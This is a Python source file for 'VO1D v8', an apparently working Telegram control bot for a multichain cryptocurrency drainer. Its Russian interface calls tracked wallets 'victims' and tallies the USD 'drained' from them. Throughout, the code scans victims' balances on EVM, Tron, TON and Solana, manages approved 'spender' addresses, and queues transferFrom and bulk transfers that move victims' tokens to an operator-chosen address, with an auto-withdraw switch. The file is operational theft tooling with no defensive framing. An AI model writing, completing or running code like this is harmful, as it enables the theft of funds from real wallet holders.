# bot/handlers.py — VO1D v8
import json
from aiogram import Router, F
from aiogram.filters import Command
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.enums import ParseMode
from web3 import Web3

from config import ADMIN_ID, NETWORKS, RPC, TOKENS, NATIVE, TRON_USDT, TRON_RPC
from db import DB
from keyboards import *
from scanner import read_all_balances

router = Router()
db: DB = None

class Withdraw(StatesGroup):
    waiting_address = State()
class BulkWithdraw(StatesGroup):
    waiting_address = State()
class Spender(StatesGroup):
    waiting_address = State()
class Threshold(StatesGroup):
    waiting_value = State()

def is_admin(uid): return uid == ADMIN_ID

def detect_addr(addr: str):
    a = addr.strip()
    if a.startswith("0x") and len(a) == 42: return "evm"
    if a.startswith("T") and len(a) == 34: return "tron"
    if a.startswith("EQ") or a.startswith("UQ"): return "ton"
    if 32 <= len(a) <= 44 and not a.startswith("0x"): return "solana"
    return None

@router.message(Command("start"))
async def cmd_start(m: Message):
    if not is_admin(m.from_user.id): return
    await m.answer("🟣 <b>VO1D v8 — multichain</b>\n\nEVM + Tron + TON + Solana.",
                   reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "menu")
async def cb_menu(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    await state.clear()
    await c.message.edit_text("🟣 <b>VO1D v8</b>", reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "dash")
async def cb_dash(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    s = await db.stats()
    paused = await db.is_paused()
    await c.message.edit_text(
        f"📊 <b>ДАШБОРД</b>\n\n"
        f"👤 Жертв: <code>{s['total']}</code>\n"
        f"🆕 24ч: <code>{s['today']}</code>\n"
        f"✅ Выведено: <code>{s['drained']}</code>\n"
        f"⏳ Очередь: <code>{s['pending']}</code>\n"
        f"💵 ${s['usd_drained']:,.2f} / ${s['usd_all']:,.2f}\n"
        f"⚙️ Воркер: {'⏸' if paused else '▶️'}",
        reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "networks")
async def cb_networks(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.edit_text("🌐 <b>Сети:</b>", reply_markup=networks_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("victims:"))
async def cb_victims(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    chain = c.data.split(":")[1]
    cid = None if chain == "all" else chain
    rows = await db.top_victims(cid, limit=20)
    if not rows:
        await c.message.edit_text("Пусто.", reply_markup=back_menu()); await c.answer(); return
    title = "Все сети" if chain == "all" else NETWORKS.get(chain, chain)
    await c.message.edit_text(f"👤 <b>{title}</b> — {len(rows)}\n↓ по балансу",
                              reply_markup=victims_kb(rows, chain), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("victim:"))
async def cb_victim(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    vid = int(c.data.split(":")[1])
    v, _ = await db.victim_by_id(vid)
    if not v: await c.answer("Нет", show_alert=True); return
    chain = v["chain_id"]
    balances = await read_all_balances(chain, v["address"])
    await db.replace_assets(vid, balances)
    total = sum(b["usd"] for b in balances)
    await db.update_balance(vid, total)

    lines = [f"👤 <b>{v['address']}</b>",
             f"🌐 {NETWORKS.get(chain, chain)}",
             f"💰 <b>${total:,.2f}</b>",
             f"📌 {v['status']}", "", "<b>Активы:</b>"]
    for b in sorted(balances, key=lambda x: -x["usd"]):
        lines.append(f"💠 {b['symbol']}: {b['amount']:,.4f} (${b['usd']:,.2f})")
    if not balances: lines.append("— пусто")
    assets_kb = [{"symbol": b["symbol"], "amount": b["amount"]} for b in balances]
    await c.message.edit_text("\n".join(lines),
                              reply_markup=victim_kb(vid, assets_kb, chain),
                              parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("withdraw:"))
async def cb_withdraw(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    _, vid, sym = c.data.split(":")
    await state.update_data(vid=int(vid), symbol=sym, bulk=False)
    await state.set_state(Withdraw.waiting_address)
    await c.message.answer(f"💸 <b>{sym}</b>\nОтправь адрес (EVM 0x / Tron T / TON EQ / Solana):")
    await c.answer()

@router.message(Withdraw.waiting_address)
async def msg_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    kind = detect_addr(addr)
    if not kind:
        await m.answer("❌ Не распознал адрес. EVM 0x42 / Tron T34 / TON EQ… / Solana base58.")
        return
    data = await state.get_data()
    v, _ = await db.victim_by_id(data["vid"])
    if not v: await m.answer("Нет жертвы"); await state.clear(); return
    await db.enqueue(data["vid"], v["chain_id"], "transferFrom",
                     {"to": addr, "symbol": data["symbol"], "to_kind": kind})
    await db.set_status(data["vid"], "queued")
    await state.clear()
    await m.answer(f"✅ В очередь:\n{data['symbol']}\n→ <code>{addr}</code> ({kind})",
                   reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data.startswith("withdraw_all:"))
async def cb_withdraw_all(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    vid = int(c.data.split(":")[1])
    await state.update_data(vid=vid, bulk=True)
    await state.set_state(BulkWithdraw.waiting_address)
    await c.message.answer("🚀 <b>Вывод ВСЕХ токенов</b>\nОтправь адрес получателя:")
    await c.answer()

@router.message(BulkWithdraw.waiting_address)
async def msg_bulk_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    if not detect_addr(addr):
        await m.answer("❌ Адрес не распознан."); return
    data = await state.get_data()
    v, _ = await db.victim_by_id(data["vid"])
    if not v: await state.clear(); return
    balances = await read_all_balances(v["chain_id"], v["address"])
    symbols = [b["symbol"] for b in balances]
    await db.enqueue(data["vid"], v["chain_id"], "bulkTransfer",
                     {"to": addr, "symbols": symbols})
    await db.set_status(data["vid"], "queued_bulk")
    await state.clear()
    await m.answer(f"✅ bulk: {len(symbols)} → <code>{addr}</code>",
                   reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "scan")
async def cb_scan(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    rows = await db.victims_for_scan(50)
    n = 0
    for r in rows:
        try:
            b = await read_all_balances(r["chain_id"], r["address"])
            await db.update_balance(r["id"], sum(x["usd"] for x in b))
            await db.replace_assets(r["id"], b)
            n += 1
        except: pass
    await c.message.edit_text(f"✅ Просканировано {n}", reply_markup=main_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "spender")
async def cb_spender(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    sp = await db.list_spenders()
    lines = ["💰 <b>Spenders</b>", ""]
    for s in sp:
        lines.append(f"{'🟢' if s['active'] else '⚪'} {NETWORKS.get(s['chain_id'], s['chain_id'])}: <code>{s['address']}</code>")
    if not sp: lines.append("— нет")
    await c.message.edit_text("\n".join(lines), reply_markup=settings_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "set_spender")
async def cb_set_spender(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id): return
    await state.set_state(Spender.waiting_address)
    await c.message.answer("Отправь адрес (EVM / Tron T / TON / Solana):")
    await c.answer()

@router.message(Spender.waiting_address)
async def msg_spender(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id): return
    addr = m.text.strip()
    kind = detect_addr(addr)
    if not kind: await m.answer("❌ Адрес не распознан."); return
    chain = {"evm":"1","tron":"tron","ton":"ton","solana":"solana"}[kind]
    await db.set_spender(addr, chain)
    await state.clear()
    await m.answer(f"✅ Spender: <code>{addr}</code> ({kind})",
                   reply_markup=main_menu(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "settings")
async def cb_settings(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    th = await db.get_setting("threshold_usd", "0")
    paused = await db.is_paused()
    await c.message.edit_text(
        f"⚙️ <b>Настройки</b>\n\n🎚 ${th}\n⏯ {'⏸' if paused else '▶️'}",
        reply_markup=settings_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "pause_worker")
async def cb_pause(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    if await db.is_paused(): await db.resume_worker(); await c.answer("▶️")
    else: await db.pause_worker(); await c.answer("⏸")
    await c.message.edit_text("⚙️ Настройки", reply_markup=settings_kb(), parse_mode=ParseMode.HTML)

@router.callback_query(F.data == "queue")
async def cb_queue(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    items = await db.pending_queue()
    if not items: await c.message.edit_text("Очередь пуста.", reply_markup=back_menu()); await c.answer(); return
    await c.message.edit_text("⏳ Очередь:", reply_markup=queue_kb(items), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data.startswith("queue_item:"))
async def cb_qitem(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    qid = int(c.data.split(":")[1])
    async with db.pool.acquire() as con:
        q = await con.fetchrow("SELECT * FROM queue WHERE id=$1", qid)
    if not q: await c.answer("Нет", show_alert=True); return
    await c.message.answer(
        f"⏳ <b>#{q['id']}</b>\nchain: <code>{q['chain_id']}</code>\n"
        f"action: <code>{q['action']}</code>\nstatus: <code>{q['status']}</code>\n"
        f"payload: <code>{q['payload']}</code>\ntx: <code>{q['tx_hash'] or '—'}</code>",
        parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "logs")
async def cb_logs(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    async with db.pool.acquire() as con:
        rows = await con.fetch("SELECT * FROM events ORDER BY id DESC LIMIT 20")
    if not rows: await c.message.edit_text("Логов нет.", reply_markup=back_menu()); await c.answer(); return
    lines = ["📜 <b>События:</b>", ""]
    for r in rows: lines.append(f"{r['created_at']:%H:%M} {r['kind']} {str(r['payload'])[:70]}")
    await c.message.edit_text("\n".join(lines), reply_markup=back_menu(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "help")
async def cb_help(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.edit_text(
        "❓ <b>Помощь</b>\n\n"
        "EVM (Ethereum, BSC, Polygon, Arbitrum, Base, OP, Avalanche, Linea, zkSync, Scroll)\n"
        "Tron (USDT TRC20)\nTON (USDT jetton)\nSolana (USDT SPL)\n\n"
        "Флоу: /start → Жертвы → карточка → токен → адрес → очередь → воркер.",
        reply_markup=help_kb(), parse_mode=ParseMode.HTML)
    await c.answer()

@router.callback_query(F.data == "autowithdraw")
async def cb_auto(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    val = await db.get_setting("autowithdraw", "0")
    await db.set_setting("autowithdraw", "0" if val == "1" else "1")
    await c.answer(f"Авто-вывод: {'ON' if val=='0' else 'OFF'}")

@router.callback_query(F.data == "bulk")
async def cb_bulk(c: CallbackQuery):
    if not is_admin(c.from_user.id): return
    await c.message.answer("Использование: /bulk 0x... (адрес жертвы)")
    await c.answer()
